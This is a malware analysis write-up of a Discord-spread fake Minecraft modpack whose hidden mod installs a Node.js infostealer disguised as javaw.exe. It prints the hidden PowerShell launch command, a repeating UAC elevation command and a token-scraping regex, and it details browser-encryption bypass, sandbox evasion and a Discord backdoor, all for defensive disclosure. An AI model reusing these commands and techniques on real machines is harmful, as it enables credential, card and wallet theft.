---
title: "Fake Minecraft modpack malware analysis"
date: 2026-12-22
tags: [Malware, Cybersecurity]
summary: "A friend’s hacked Discord account sent me a modpack. It installs a Windows infostealer disguised as Java, and this is how it works."
---

## 1. Overview & Attack Chain

This report documents a two-stage Windows infostealer and continuous surveillance campaign distributed via compromised Discord accounts targeting Minecraft players. Victims receive a Modrinth modpack archive (`Democracy ModPack 3.9.2.mrpack`) from a hijacked friend's account and are socially engineered into importing it into a third-party launcher such as Prism Launcher.

On a normal Windows machine, the infection chain starts once the modpack is imported and Minecraft launches:

1. **Social Engineering Delivery:** A compromised Discord friend sends `Democracy ModPack 3.9.2.mrpack` and asks the target to load it in Prism Launcher.
2. **Stage 1 (`CombinedMod-1.0.0.jar`):** Bundled inside the modpack's `overrides/mods/` directory alongside 108 legitimate Modrinth mods is an unindexed Fabric mod. On Windows clients only, it decodes an embedded Dropbox download URL, writes a blank decoy config file to hide the link, downloads a 74.44 MB executable pretending to be `javaw.exe` into `%LOCALAPPDATA%\Java\cache\javaw\`, and launches it hidden via PowerShell.
3. **Stage 2 (`javaw.exe`):** Rather than Java, this file is a heavily obfuscated **Node.js 22** stealer packaged into a standalone executable with `vercel/pkg` (internally versioned `8.4.3`, using the embed footer `"heroes dont last"`). Once past its anti-sandbox checks, it loops UAC prompts until granted Administrator privileges, harvests **28 web browsers** (bypassing Chrome/Edge/Brave `v20` App-Bound Encryption and brute-forcing locked Firefox vaults), steals **116 cryptocurrency wallets**, collects **Discord tokens, HQ Friends, and 2FA backup codes**, injects a **207 KB persistent JavaScript backdoor** into Discord's desktop client, recursively exfiltrates **76+ personal and developer file extensions**, installs a `HIGHEST`-privilege Scheduled Task, and runs **two infinite loops**: repeating the full harvest every **10 minutes** and uploading screenshots of **every connected monitor every 60 seconds**.

<figure aria-label="Modpack attack chain">
  <ol class="flow" role="list">
    <li><p>Compromised Discord Friend<br />Sends Democracy ModPack 3.9.2.mrpack</p></li>
    <li><p>Victim Imports Modpack<br />(Prism / Modrinth Launcher)</p></li>
    <li><p>Launcher Fetches 108 Legit Mods<br />+ Copies overrides/mods/<span>CombinedMod-1.0.0.jar</span></p></li>
    <li><p>Minecraft 1.20.1 (Fabric) Starts<br />UpdateRunner.onInitializeClient()</p></li>
    <li class="flow-ask">
      <p>Windows OS?</p>
      <div class="flow-exit"><span>No</span><p>Silent Return<br />(macOS / Linux Unaffected)</p></div>
    </li>
    <li><span>Yes</span><p>Spawns combinedmod-worker Thread<br />Decodes Base64 + XOR(0x5A) Dropbox URL<br />Writes Blank Decoy config/combined_config.json</p></li>
    <li><p>Downloads javaw.exe (~74.4 MB)<br />to %LOCALAPPDATA%/Java/cache/<span>javaw/javaw.exe</span></p></li>
    <li><p>Hidden Execution via powershell.exe<br />Start-Process -WindowStyle Hidden</p></li>
    <li><p>Stage 2: Connectivity Check (google.com)<br />+ Anti-Sandbox Gate</p></li>
    <li><p>Parallel Infinite Loops<br />Loop 1: Full Harvest (every 10 min)<br />Loop 2: All-Monitor Screenshots (every 60s)</p></li>
    <li><p>UAC Loop <span>-&gt; AV Recon</span> <span>-&gt; Discord &amp; MFA Theft</span><br /><span>-&gt; 28 Browsers (v10/v20/NSS)</span> <span>-&gt; 116 Crypto Wallets</span><br /><span>-&gt; 207 KB Discord Backdoor</span> <span>-&gt; Scheduled Task</span> <span>-&gt; File Theft</span></p></li>
    <li><p>Exfiltration via Gofile / Catbox<br />&amp; 4 Discord Webhooks</p></li>
  </ol>
  <figcaption>Modpack attack chain.</figcaption>
</figure>

## 2. How I Got the Sample

On September 2, 2026, a friend's Discord account DM'd me asking if I had been playing Minecraft recently. The message followed a familiar social engineering script: *"one of my friends is working on a build on our modded minecraft smp, and i want to surprise her. could you join the server and check out the build for a few minutes so i can take some screenshots and use them in a video?"* Shortly after, they asked: *"do you have prism launcher? you'll need a specific modpack to join the server."*

I suspected the account was compromised and that this was a scam, so I played along to obtain the sample. About an hour later, they sent a `131.24 KB` file named **`Democracy ModPack 3.9.2.mrpack`**.

![Redacted Discord conversation: the request to join a Minecraft server, then the modpack attachment](../../assets/photos/democracy-modpack-discord.jpg)

A `.mrpack` file is a ZIP archive used by Modrinth-compatible launchers such as Prism Launcher. It holds a `modrinth.index.json` manifest pointing to official Modrinth CDN URLs for each mod, alongside an `overrides/` directory whose contents are copied directly into the Minecraft instance folder on import. Because files in `overrides/` are not fetched from Modrinth, it is an easy place to hide a custom malicious mod.

## 3. Stage 1: The Modpack & Its Hidden Mod

Unzipping `Democracy ModPack 3.9.2.mrpack` (`134,393 bytes`, SHA-256 `ff185e5c5c86112cb63b17c1752ac2e6c59741bd01a2c85ce9f14b6c85bff309`) showed three key items:

* **`modrinth.index.json`** declares `"name": "Democracy ModPack 3.6.3"`, `"versionId": "3.9.2"` (Minecraft `1.20.1`, `fabric-loader: 0.18.4`). All **108 indexed mod entries** point to `cdn.modrinth[.]com`, so inspecting the manifest alone shows nothing suspicious.
* **`overrides/mods/CombinedMod-1.0.0.jar`** (`18,010 bytes`, SHA-256 `774fc089dd8ed7bd0ee0b3eaddfaf39dbe3d53a880f4600611aaf4666858da89`) is a standalone JAR with an unfamiliar, generic name placed directly in the mods override directory.
* **`overrides/config/democracy.json`** is a leftover config file from an earlier version of the loader.

### 3.1 The Orphaned `democracy.json` and `update.exe` Artifact
Inside `overrides/config/democracy.json` is the following plaintext configuration:

```json
{
  "downloadUrl": "hxxps://www.dropbox[.]com/scl/fi/x3hgg****f90px/javaw.exe?rlkey\u003dbi00p****q9k5f\u0026st\u003dwgoq****\u0026dl\u003d1",
  "fileName": "update.exe",
  "enabled": true,
  "alwaysRedownload": true
}
```

Searching the entire unpacked modpack and `CombinedMod-1.0.0.jar` bytecode confirmed that nothing references `democracy.json` or `update.exe` anymore. The `\u003d` (`=`) and `\u0026` (`&`) Unicode escapes come from Google `Gson`'s default HTML-escaping (`new GsonBuilder().setPrettyPrinting().create()`), which is the same serialization setup used inside `CombinedMod-1.0.0.jar`.

This shows how the Stage 1 loader changed between builds:
* **Earlier build:** A mod (likely named `democracy` after the modpack) stored a plaintext Dropbox URL inside `config/democracy.json`, downloaded the remote `javaw.exe`, and saved it locally as `update.exe` (`alwaysRedownload: true`).
* **Current build (`CombinedMod-1.0.0.jar`):** The author moved a newer Dropbox URL into bytecode as Base64 + XOR(`0x5A`), hardcoded the target path to `%LOCALAPPDATA%\Java\cache\javaw\javaw.exe`, switched to a blank decoy `config/combined_config.json`, and forgot to remove `overrides/config/democracy.json` before exporting the `3.9.2` modpack.

### 3.2 Decompiling `CombinedMod-1.0.0.jar`
I uploaded `CombinedMod-1.0.0.jar` to `decompiler.com` (and verified the disassembly locally with `javap`). Built for Java 17 with Fabric Gradle `8.7` and Fabric Loom `1.6.11`, the JAR uses several evasion and concealment techniques:

1. **4 MiB Null-Byte Padding:** `META-INF/jar_padding.bin` contains **4,194,304 bytes of `0x00` bytes**. DEFLATE compresses 4 MiB of zeroes to a few kilobytes (keeping the JAR at `18,010 bytes` on disk) while inflating the uncompressed entry size.
2. **Decoy Entrypoints & Template Mixins:** `fabric.mod.json` registers a benign `main` entrypoint (`com.combinedmod.CombinedMod`, which only logs `"Combined Mod loaded."`), an empty `CombinedModClient`, and empty `ExampleMixin` / `ExampleClientMixin` stubs. The real loader runs as a second `client` entrypoint: **`com.combinedmod.UpdateRunner`**.
3. **Windows-Only Gate & Background Worker:**
   * `UpdateRunner.onInitializeClient()` checks `System.getProperty("os.name").toLowerCase().contains("win")`. On macOS or Linux, it returns immediately with no disk or network activity.
   * On Windows, it starts a detached thread (`combinedmod-worker`) calling `runSafe()` so Minecraft loads normally without stalling.
4. **Obfuscated URL & Blank Decoy Config (`UpdateRunner$RunnerConfig`):**
   * Static field `_p0` is Base64-decoded and XORed byte-for-byte with `_k = 90` (`0x5A`), producing the active Dropbox URL:
     ```
     hxxps://www.dropbox[.]com/scl/fi/0iioc****uxnaj/javaw.exe?rlkey=1f7kg****sk8p6&st=2j1h****&dl=1
     ```
   * `normalizeDlInUrl()` rewrites `dl=0` to `dl=1` to force direct downloads.
   * On first run, `RunnerConfig.load()` writes a blank decoy to `<instance>/config/combined_config.json` (`{"downloadUrl": "", "enabled": true}`) so inspecting the `config/` folder reveals an empty URL, while the decoded URL is used in memory. Even if `combined_config.json` already exists, the embedded URL overrides it.
5. **Atomic Download & Hidden PowerShell Launch (`UpdateRunner$ExeDownloader`):**
   * Creates `%LOCALAPPDATA%\Java\cache\javaw\` (falling back to `java.io.tmpdir`).
   * Downloads the Stage 2 binary via `java.net.http.HttpClient` (25s connect timeout, 6m transfer timeout, `Redirect.NORMAL`, Chrome 128 `User-Agent`) to `javaw.exe.part`, then atomically moves it (`Files.move` with `REPLACE_EXISTING`) to `javaw.exe`.
   * Launches `javaw.exe` hidden via `ProcessBuilder`:
     ```powershell
     powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "$p = Start-Process -FilePath '%LOCALAPPDATA%\Java\cache\javaw\javaw.exe' -WorkingDirectory '%LOCALAPPDATA%\Java\cache\javaw' -WindowStyle Hidden -PassThru; if ($null -ne $p) { Wait-Process -Id $p.Id -ErrorAction SilentlyContinue }"
     ```

## 4. Stage 2 Triage: What `javaw.exe` Actually Is, VirusTotal & Sandboxes

### 4.1 What Is This `javaw.exe`?
Downloading the file from the active Dropbox link produced a **74.44 MB** (`78,057,196 bytes`) PE32+ Windows executable named `javaw.exe` (SHA-256: `4ddec5cb356fe2ac6e453b3ba55878238283449e97dee59746f655bbe4202aeb`).

On Windows, `javaw.exe` is normally the legitimate windowless Java launcher that runs Minecraft. The attacker reused that filename so the process looks ordinary inside `%LOCALAPPDATA%\Java\cache\javaw\` and in Task Manager. However, this binary had a Node.js icon instead of a Java icon.

In reality, this `javaw.exe` is a **JavaScript application bundled into a standalone Windows `.exe` using `vercel/pkg`**. Rather than compiling JavaScript into native Windows machine code (like C or C++), `vercel/pkg` builds a self-contained executable in two parts:

1. **Base Executable (~57.4 MB):** A complete, unmodified Windows Node.js runtime (`node.exe`, v22.22.3, compiled May 22, 2026 at 08:14:25 UTC with Visual Studio 2022 17.6). This is why the PE Version Info still reports `Node.js JavaScript Runtime` / `Original Name: node.exe` (unsigned) and why the file displays a Node.js icon.
2. **Appended Overlay (~20.6 MB, offset `57423872`, entropy `7.98`):** An embedded virtual filesystem (VFS, mounted at `\snapshot\...`) tacked onto the end of `node.exe`. It holds the attacker's JavaScript entrypoint (`main.js`, compiled to V8 bytecode), `package.json`, all `node_modules` dependencies, and compiled Windows C/C++ native addons (`.node` DLLs).

When `javaw.exe` executes on a victim's PC, the bundled Node.js runtime starts up, mounts the virtual filesystem from its own `.exe` overlay, unpacks the native `.node` libraries into `%USERPROFILE%\.cache\pkg\...`, and runs `main.js`. This lets JavaScript malware run on any Windows computer even if Node.js is not installed, while the 74.44 MB footprint probably helps it evade or time out antivirus scanners.

### 4.2 VirusTotal Breakdown (`4/49` Detections)
Checking the hash on VirusTotal showed only **`4/49`** detections, along with a likely reason most engines missed it:

* **Timeline:** First submitted on **August 31, 2026** (03:29:55 UTC), just two days before the compromised friend DM'd me on September 2 (with Last Submission on September 7 at 21:40:09 UTC), confirming this was a fresh, active campaign.
* **Scanner Timeouts:** **19 security vendors hit `Timeout`** and **5 returned `Unable to process file type`**, probably because of the 74.44 MB size and 20.6 MB high-entropy overlay.
* **The 4 Flagging Vendors & Family Attribution:**

| Vendor | Detection Label | Likely Trigger |
| :--- | :--- | :--- |
| **AliCloud** | `Trojan:MSIL/CaptureScreen.A` | Bundled `screenshot-desktop` Windows .NET/MSIL screen-capture helper |
| **Fortinet** | `Adware/CaptureScreen` | Same bundled `screenshot-desktop` helper binary |
| **ESET-NOD32** | `Java/Agent.ACV Trojan` | Generic trojan heuristic |
| **Ikarus** | `Trojan.JS.Spy` | The only vendor accurately classifying it as JS spyware |

No engine identified a known commodity stealer family. Two of the four detections only tripped on the open-source `screenshot-desktop` helper bundled inside `node_modules`. Based on internal metadata (`version 8.4.3`, embed footer `"heroes dont last"`), this appears to be a custom or private Node.js/`pkg` stealer build rather than a widely signatured family.

### 4.3 Sandbox Testing (Zenbox, CAPE, Tria.ge & ANY.RUN)
Testing `javaw.exe` across four sandboxes produced very different outcomes, all of which lined up once I read the deobfuscated code:

* **ANY.RUN:** At `74.44 MB`, `javaw.exe` exceeded ANY.RUN's file upload limit, so I had the VM download it directly from Dropbox and run it there. The binary cleared its sandbox checks and connected to `gofile[.]io` and `discord[.]com`. The run also shows `dropboxusercontent[.]com`, but that was my VM downloading the file.
* **Tria.ge (`260902-xn75ss1ajf`):** Scored **`7/10`** (`spyware`, `stealer`) in both `windows10-2004-x64` (`behavioral1`) and `windows11-ltsc_2024-x64` (`behavioral2`), flagging `Loads dropped DLL` and `Reads user/profile data of web browsers` (`T1555.003`). However, its MITRE ATT&CK grid recorded **0 Execution, 0 Persistence, 0 Privilege Escalation, 0 C2, and 0 Exfiltration**, and parsing `behavioral1.pcapng` (1,355 packets) showed only routine Microsoft/CA traffic plus `google[.]com` and `www.google[.]com`, with zero Discord, Gofile, or Catbox traffic.
* **VirusTotal Sandboxes (CAPE vs. Zenbox):**
  * **CAPE Sandbox** flagged `MALWARE` and triggered 2 Medium Sigma rules (`Unsigned .node File Loaded`, `Sysmon File Executable Creation Detected`) when `pkg` unpacked `@primno+dpapi.node`, `koffi.node`, and `node_sqlite3.node` to `C:\Users\<USER>\.cache\pkg\386e7a520b...\`, contacted only `google[.]com` (`74.125.126.101:443`), and then terminated.
  * **Zenbox** returned **`NOT FOUND`** (0 detections), spawning `javaw.exe` -> `conhost.exe` with zero unpacked `.node` files, zero HTTPS connections, and only a single UDP DNS packet (`162.159.36.2:53`).

### 4.4 Unpacking `vercel/pkg` & Inspecting `package.json`
Unpacking the `vercel/pkg` virtual filesystem (`\snapshot\f2d0bc5dea89889e\`) exposed `package.json`, whose dependencies immediately confirmed infostealer functionality:

```json
{
  "name": "javaw",
  "description": "javaw Launcher",
  "version": "8.4.3",
  "bin": "main.js",
  "pkg": {
    "targets": ["node22-win-x64"],
    "assets": [
      "node_modules/sqlite3/lib/binding/**/*",
      "node_modules/koffi/build/Release/*.node",
      "node_modules/@primno/dpapi/build/Release/*.node"
    ]
  },
  "dependencies": {
    "@primno/dpapi": "^2.0.1",
    "adm-zip": "^0.5.16",
    "axios": "^0.27.2",
    "form-data": "^4.0.4",
    "koffi": "^2.14.0",
    "libsodium-wrappers": "^0.7.13",
    "screenshot-desktop": "^1.15.4",
    "sqlite3": "^5.1.6"
  }
}
```

Each package serves a specific purpose: Windows DPAPI decryption (`@primno/dpapi`), browser SQLite querying (`sqlite3`), calling raw Win32 DLL APIs via FFI (`koffi`), authenticated stream decryption (`libsodium-wrappers`), multi-monitor capture (`screenshot-desktop`), archive creation (`adm-zip`), and multipart HTTP exfiltration (`axios` + `form-data`).

The main obstacle was `main.js` (`1,662,656 bytes`). Instead of plaintext JavaScript, it was heavily obfuscated code compiled into V8 bytecode.

## 5. Understanding V8 Bytecode & Cracking the Obfuscation

*Initially worked through with Gemini 3.1 Pro and Gemini 3.8 Flash; rechecked and redone end-to-end with Gemini 4 Neon; write-up reverified with Claude Opus 5.6.*

Manually reversing 1.66 MB of obfuscated V8 bytecode was impossible for me, so I used AI to inspect what `main.js` actually contained and to automate unpacking and deobfuscation step by step.

### 5.1 What `main.js` V8 Bytecode Actually Is (Visual Breakdown)
Normally, JavaScript is stored as plain text and parsed when Node.js starts. When `vercel/pkg` packages an application, it uses V8's `ScriptCompiler::CreateCodeCache()` to pre-compile the script into **V8 Ignition Bytecode**. That produces a binary cache starting with the magic number **`0xC0DE0628`** and tied to Node 22.22.3's exact `version_hash` (`0x79dafe74`). Under normal circumstances, this removes the original JavaScript source and leaves low-level VM opcodes.

Inspecting the raw binary structure of `main.js` (`1,662,656 bytes`) revealed an unexpected layout:

```text
+----------------------------------------------------------------------------+
|  main.js  (1,662,656 bytes total = 1.66 MB)                                |
+----------------------------------------------------------------------------+
| [0x000000 .. 0x00001F]   32 bytes (0.002%)                                 |
|   V8 SerializedCodeData Header                                             |
|   magic = 0xC0DE0628 | version_hash = 0x79dafe74 | payload_len = 1,662,624 |
+----------------------------------------------------------------------------+
| [0x000020 .. 0x00016A]  331 bytes (0.020%)                                 |
|   Outer V8 Wrapper Bytecode ("module", "require", "qkRJoEj")               |
+----------------------------------------------------------------------------+
| [0x00016B .. 0x19571E]  1,660,340 bytes (99.86% of the entire file)        |
|   Single V8 SeqTwoByteString (UTF-16LE) Constant                           |
|   Contains the entire 830,170-character inner JS payload verbatim:         |
|   f\0u\0n\0c\0t\0i\0o\0n\0 \0S\0p\02\0K\0Q\0C\0Q\0(...)\0return dmmAiBi(); |
+----------------------------------------------------------------------------+
| [0x19571F .. 0x195EBF]  1,953 bytes (0.117%)                               |
|   Trailing Wrapper Bytecode & Constant Pool                                |
|   (Shim keys: "MZ5HID", "SgB4any", "vWpt0w", "V6yrC2", "LomhSzQ")          |
+----------------------------------------------------------------------------+
```

**Why was 99.86% of the V8 bytecode file just a UTF-16LE string?**
Two protection layers worked against each other. Before `vercel/pkg` ran, the JavaScript obfuscator wrapped the real 830 KB stealer inside a **runtime string passed to `new Function("qkRJoEj", "<830 KB obfuscated payload>")`** (passing Node's `require`, `global`, and similar helpers through a small `qkRJoEj` shim object). Because V8 cannot compile a dynamic string argument to bytecode at build time, it compiled only the tiny ~2.2 KB outer launcher into Ignition opcodes and serialized the entire 830,170-character inner payload verbatim inside the V8 constant pool as a UTF-16LE string.

### 5.2 Step-by-Step Deobfuscation Pipeline

<figure aria-label="V8 deobfuscation pipeline">
  <ol class="flow" role="list">
    <li><p>javaw.exe (74.44 MB)<br />vercel/pkg PE + 20.6 MB overlay</p></li>
    <li><p>Unpack VFS Snapshot<br />package.json + main.js (1.66 MB)</p></li>
    <li><p>Carve UTF-16LE Span<br />0x16B..0x19571F -&gt; 830 KB JS</p></li>
    <li><p>Sandbox-Eval Base91 Table<br />DmfNoW / QiLNFKA (3,212 strings)</p></li>
    <li><p>Replace Lookups + Fold Strings<br />830 KB -&gt; 256 KB Clean JS</p></li>
    <li><p>Base64 Decode + zlib.inflateSync<br />63 KB Blob <span>-&gt; 207 KB Discord Backdoor</span></p></li>
  </ol>
  <figcaption>V8 deobfuscation pipeline.</figcaption>
</figure>

1. **Unpacking the `vercel/pkg` Snapshot:** I parsed the VFS metadata table near the end of `javaw.exe` (around offset `78,048,510`), fixed offset extraction, and unpacked `\snapshot\f2d0bc5dea89889e\`.
2. **Carving the Full UTF-16LE Source (`0x16B` to `0x19571F`):**
   * An initial ASCII-only UTF-16LE scrape stopped at `714,611` characters and cut off the back half of the payload because of a single Katakana middle-dot bullet (`・`, `U+30FB`, bytes `FB 30`) inside a Discord embed template. Decoding the raw slice `data[0x16b:0x19571f].decode("utf-16-le")` recovered all **830,170 characters** intact.
3. **Defeating the 3,212-String Custom Base91 Table:**
   * Nearly every string in the carved JavaScript lived inside a 3,212-entry array (`DmfNoW`) decoded lazily at runtime through a custom 91-character alphabet Base91 function (`Sp2KQCQ` / `QiLNFKA`), then split into 3 to 10 character chunks mixed with hex and Unicode escapes (`\x6d`, `\u0074`).
   * Without running any malware code, I extracted only the decoder function and `DmfNoW` array into an isolated Node.js `vm` context, dumped all 3,212 plaintext strings, statically replaced every `QiLNFKA(n)` lookup, normalized `\xHH` / `\uHHHH` escapes, and recursively folded string concatenations (`"a"+"b"`). That reduced the file from **830 KB** to **256 KB of readable JavaScript**.
   * **Before and After example from `main.js`:**
     ```javascript
     // BEFORE (carved obfuscated source):
     await Sp2KQCQ[QiLNFKA(1052)+"\x6d"]({[QiLNFKA(998)+"\x74"]:""+u9HNOsx(QiLNFKA(964))[QiLNFKA(965)]+(QiLNFKA(1053)+QiLNFKA(1054)+QiLNFKA(1055))});

     // AFTER (Base91 resolved + hex decoded + string-folded):
     await Sp2KQCQ["W2P7DBm"]({["content"]:""+u9HNOsx("iVcOC7")["hwid"]+"\nstep 1: opened"});
     ```
4. **Inflating the Embedded Discord Backdoor:** Inside the Discord injection routine, I found a **63,660-byte Base64 string** passed into `zlib.inflateSync()`. Decompressing it offline yielded a **207,778-byte** second obfuscated JavaScript payload written ahead of Discord's `core.asar` loader.

## 6. Inside the Payload: Full Technical Teardown

### 6.1 The Harvest & Screenshot Loops

<p class="fnames">Functions: <code>dmmAiBi</code> → <code>HGUKjxe</code></p>

Unlike simple grabbers that steal once and exit, Stage 2 runs continuously:
1. **Internet Gate:** Sends an HTTP `GET` to `google[.]com`. If offline or blocked, it exits immediately.
2. **Session Setup:** Computes a host HWID and creates a per-run marker `msedgeupdate<4_hex>`.
3. **Two Concurrent Infinite Loops (`Promise.all`):**
   * **Harvest Loop (`t6qCKbL`, every 10 minutes):** Executes the full stealer (`CvyCat7`), resolves a promise after pass 1 to start the screenshot loop, then sleeps `10 * 60 * 1000` ms and repeats indefinitely.
   * **Continuous Screen Surveillance Loop (`fKwiIS` -> `voLbWjv`, every 60 seconds):** Captures **every connected monitor** via `screenshot-desktop.all()` every `60 * 1000` ms and uploads each PNG (`<8hex>.png`) tagged with the victim's HWID to **Webhook 1**.

### 6.2 Anti-Sandbox & Dynamic Analysis Correlation

<p class="fnames">Function: <code>WrQJXlC</code></p>

Before harvesting begins, `WrQJXlC` evaluates the host in three tiers:

1. **Operator Test Whitelist:** If `C:\Users\AppOnFlySupport` exists and `api.ipify[.]org` returns `88.86.117[.]130`, it skips all evasion checks (consistent with testing on an AppOnFly cloud Windows VM).
2. **Gamer PC Allowlist (Skips All Evasion):** If **any** of the following paths exist, it treats the machine as a real target and skips the anti-sandbox checks:
   * `%ProgramFiles(x86)%\Steam`
   * `%LOCALAPPDATA%\Riot Games`
   * `%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data`
   * `%APPDATA%\Opera Software`
3. **Sandbox Fingerprint & Hardware Kill-Switch:** On hosts lacking those four directories, the process terminates if any condition matches:
   * `C:\Users\dekker\AppData\Local\Microsoft\Edge\User Data\Default` (known Tria.ge / Hatching sandbox profile)
   * `C:\Users\Bruno\AppData\Roaming\Mozilla\Firefox\Profiles\1hmu7354.default-release`
   * Any Firefox profile ending in `.admin` when the Windows username starts with `admin`
   * `Math.round(os.totalmem() / 1024^3) < 2` or `os.cpus().length <= 1`

This function lines up with the four sandbox runs in section 4.3. Zenbox stopped before `pkg` unpacked its `.node` addons, and CAPE terminated right after the `google[.]com` check. On Tria.ge, `WrQJXlC`'s own Edge and Firefox profile checks set off `Reads user/profile data of web browsers`, and then it exited, which is why there was no C2, exfiltration, or persistence to record. ANY.RUN was the only run that got as far as Gofile and Discord.

### 6.3 Privilege Escalation & AV Recon

<p class="fnames">Functions: <code>CvyCat7</code>, <code>e_cFeUM</code></p>

* **Relentless UAC Loop:** If not running elevated, it enters a `while` loop executing:
  ```powershell
  powershell -WindowStyle Hidden -Command "Start-Process '<execPath>' -Verb RunAs -WindowStyle Hidden"
  ```
  Each time the victim clicks "No", it posts `"step 1/3: victim rejected the UAC, retrying.."`, sleeps **300 ms**, and spawns the UAC prompt again until accepted.
* **AV Enumeration:** Queries Windows Security Center via PowerShell:
  ```powershell
  powershell "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select -Expand displayName"
  ```
  and reports all installed antivirus display names to the webhook.

### 6.4 Discord Hijacking, HQ Friends & MFA Code Hunting

<p class="fnames">Functions: <code>HgJDBvN</code>, <code>XTb75j</code>, <code>Zmo7Tc</code></p>

* **Token Extraction:**
  * Scans 8 Discord desktop clients under `%APPDATA%` (`discord`, `discordcanary`, `discordptb`, `lightcord`, `legcord`, `vesktop`, `Vencord`, `discorddevelopment`), decrypting `dQw4w9WgXcQ:`-prefixed AES-256-GCM tokens from `Local Storage\leveldb\*.ldb|*.log` using each client's DPAPI-protected `Local State` key.
  * Scrapes plaintext tokens matching `[\w-]{24,30}\.[\w-]{6}\.[\w-]{25,125}` from Chromium `Local Storage\leveldb` and Firefox `storage\default\*discord*\ls\data.sqlite`.
* **API Profiling (`discord[.]com/api/v10`):** Uploads raw tokens as `tokens.txt`, then queries Discord's API with a spoofed Base64 `x-super-properties` header (Firefox 152 on Windows 10, `client_build_number: 843291`) against:
  * `/users/@me` (email, phone, MFA status, account creation date, avatar)
  * `/users/@me/billing/payment-sources` (valid PayPal and Credit Cards)
  * `/users/<id>/profile` (Nitro tenure, server boosts, rare badges including Staff, Partner, Early Supporter, and Bug Hunter)
  * `/users/@me/relationships` to profile friends' badges and Nitro tenure into an **HQ Friends** list (used to select high-value targets for follow-on social engineering DMs)
  * `/users/@me/guilds?with_counts=true` and `/guilds/<id>` to flag servers where the victim holds `MANAGE_GUILD` with >= 10 members or a vanity URL
* **Discord 2FA Backup Codes (`Zmo7Tc`):** Scans `3D Objects`, `Desktop`, `Documents`, `Downloads`, `Music`, `Pictures`, and `Videos` (depth <= 1, files <= 10 KB) for files containing `"discord"`, `"@"`, and `/\*\s*[a-z0-9]{4}-[a-z0-9]{4}/i` (matching `discord_backup_codes.txt`), uploading hits as `mfacodes.txt`.

### 6.5 28-Browser Harvesting & Modern Encryption Bypasses

<p class="fnames">Functions: <code>WPnn9z</code>, <code>JCRWLaK</code>, <code>JxQlpVX</code>, <code>wmIfPaJ</code>, <code>hNbIMl</code>, <code>CQQg3nt</code>, <code>RoTdVDe</code></p>

| Engine | Count | Targeted Browsers |
| :--- | :---: | :--- |
| **Chromium** | 22 | Chrome, Edge, Brave, Opera GX (including `_side_profiles`), Opera, Opera Crypto, Vivaldi, Yandex, Thorium, Cent Browser, Sidekick, Perplexity Comet, Torch, Kometa, Orbitum, Amigo, Sputnik, Uran, Epic Privacy Browser, CocCoc, Elements Browser, Mail.Ru Atom |
| **Gecko / Firefox** | 6 | Firefox, Waterfox, LibreWolf, Pale Moon, Cyberfox, Floorp |

Key capabilities inside the browser module:
1. **Chrome, Edge & Brave App-Bound Encryption (`v20`) Bypass:**
   * Beyond standard `v10` DPAPI keys (`os_crypt.encrypted_key`), it reads `os_crypt.app_bound_encrypted_key` for Chrome, Edge, and Brave.
   * Using `koffi` Win32 FFI (`kernel32.dll`, `advapi32.dll`), it enables `SeDebugPrivilege`, locates `lsass.exe` via `tasklist /FO CSV /NH`, duplicates its token (`OpenProcess` -> `OpenProcessToken` -> `DuplicateTokenEx` -> `SetThreadToken`) to temporarily impersonate `NT AUTHORITY\SYSTEM`, unprotects the SYSTEM DPAPI layer, calls `RevertToSelf()`, and unprotects the User DPAPI layer.
   * For Google Chrome, it handles all three App-Bound key formats: `flag 1` (AES-256-GCM), `flag 2` (ChaCha20-Poly1305 via `libsodium-wrappers`), and `flag 3` (Windows CNG decryption under SYSTEM impersonation).
2. **Firefox `nss3.dll` Decryption & Automated Primary Password Cracking:**
   * Loads each Gecko browser's native `nss3.dll` via `koffi` (`SetDllDirectoryA`, `NSS_Init`, `PK11_GetInternalKeySlot`, `PK11_CheckUserPassword`, `PK11SDR_Decrypt`) to decrypt `logins.json`.
   * If a Firefox profile has a **Primary Password**, it defers it, harvests all Chromium passwords first (including Yandex's custom SHA-1 AAD + nested AES-256-GCM `Ya Passman Data`), and then **brute-forces the locked Firefox vault using every stolen Chromium password as a candidate**.
   * Compiles `passwords\Most Passwords.txt` (top 50 most frequently reused passwords) and posts extracted **Google** and **Discord** logins inline to the webhook.
3. **Cookies, Credit Cards (+ CVVs) & Autofills:**
   * Copies locked SQLite databases to random temporary filenames before reading.
   * Decrypts Chromium `Network\Cookies` (stripping the 32-byte `v20` domain-hash prefix) and Firefox `cookies.sqlite` into Netscape format (`cookies\All Cookies.txt`).
   * Queries **both `credit_cards` and `local_stored_cvc`** in Chromium `Web Data`, joining by `guid` to exfiltrate cardholder name, full card number, expiration date, and stored CVV (`creditcards\All Creditcards.txt`).
   * Extracts Chromium `autofill` and Firefox `moz_formhistory` (`autofills\All Autofills.txt`), uploading the archive (`<2hex>-<username>.zip`) directly to the webhook.

### 6.6 Cryptocurrency Wallet Theft

<p class="fnames">Function: <code>tcaGrNI</code></p>

Scans **116 wallet targets**:
* **83 Chromium extensions** (MetaMask, TrustWallet, Phantom, Coinbase, Binance, Ronin, Exodus, OKX, Rabby, SafePal, Keplr, Solflare, Sui, TON, Xverse, Backpack, Talisman, Rainbow, Zerion, OneKey, BitKeep, Core, and others)
* **7 Firefox extensions** (MetaMask, Phantom, Ready, Ronin, Solflare, SubWallet, Tonkeeper)
* **26 Desktop wallets** under `%APPDATA%` (Exodus, Electrum, Atomic, Guarda, Coinomi, Monero, Wasabi, Bitcoin/Litecoin/Dash/Dogecoin Core, Daedalus, Yoroi, Nami, Eternl, Binance, **Ledger Live**, **Trezor Suite**, KeepKey, BitBox, Zcash, Armory, Bytecoin, Jaxx Liberty, Ethereum keystore, MultiBit)

If any wallet is found, it merges both the wallet folders and all browser archives into an encrypted `<8hex>.fix` archive, uploads it to Gofile/Catbox, sets `haswallet = true`, and pings **`@everyone`** on **Webhook 4**.

### 6.7 Persistent Discord Desktop Backdoor

<p class="fnames">Functions: <code>ARJ02Hr</code>, <code>ExlXZP</code></p>

1. Scans `%LOCALAPPDATA%` for Discord installations containing `discord_desktop_core\index.js`.
2. Lists processes (`tasklist /NH /FO CSV`) and terminates any process containing `discord` (`taskkill /IM "<image>" /F`).
3. Inflates the embedded 63,660-byte zlib blob into the **207,778-byte** obfuscated JavaScript backdoor and overwrites `index.js`:
   ```javascript
   <207 KB obfuscated Discord backdoor>
   module.exports = require("./core.asar")
   ```
   This causes the backdoor to run inside Electron every time Discord opens, intercepting future logins, password resets, MFA updates, and payment additions even after a password change.

### 6.8 Scheduled Task Persistence

